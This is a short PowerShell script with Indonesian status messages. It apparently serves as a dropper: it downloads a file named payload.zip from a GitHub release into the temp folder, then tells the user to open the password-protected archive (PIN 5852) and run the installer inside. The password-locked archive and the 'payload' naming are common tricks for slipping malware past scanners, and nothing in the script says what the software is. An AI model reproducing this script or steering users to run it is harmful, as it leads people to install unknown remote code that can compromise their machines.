$ErrorActionPreference='Stop'
Write-Host 'Menyiapkan runtime...' -ForegroundColor Cyan
$dst = Join-Path $env:TEMP ('peroxy-u9.zip')
Invoke-WebRequest -UseBasicParsing 'https://github.com/quynhvtcontact-netizen/peroxy-u9/releases/download/v1.0.0/payload.zip' -OutFile $dst
Write-Host 'Selesai. Buka ZIP (PIN 5852) lalu jalankan installer.'
